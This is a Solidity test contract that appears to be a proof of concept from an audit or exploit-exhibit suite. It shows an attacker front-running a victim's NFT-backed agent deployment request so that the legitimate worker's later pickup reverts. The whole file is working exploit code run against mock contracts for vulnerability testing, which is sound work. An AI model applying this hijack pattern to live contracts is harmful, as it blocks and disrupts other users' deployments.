// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_542_L05_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private constant VICTIM = address(0xB0B);
    address private constant ATTACKER = address(0xBAD);

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function _createAgentRequest(address user, uint256 tokenId, bytes32 pid)
        private
        returns (bytes32 req)
    {
        nft.mint(user, tokenId);
        vm.prank(user);
        req = blueprint.createAgentWithNFT(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));

        _setupNFT();

        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _createAgentRequest(VICTIM, 1, pid1);

        vm.startPrank(workerAddress);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker pickup before attack failed");

        bytes32 pid2 = keccak256("project-2");
        bytes32 req2 = _createAgentRequest(VICTIM, 2, pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        vm.startPrank(workerAddress);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker pickup after hijack should revert");
    }
}
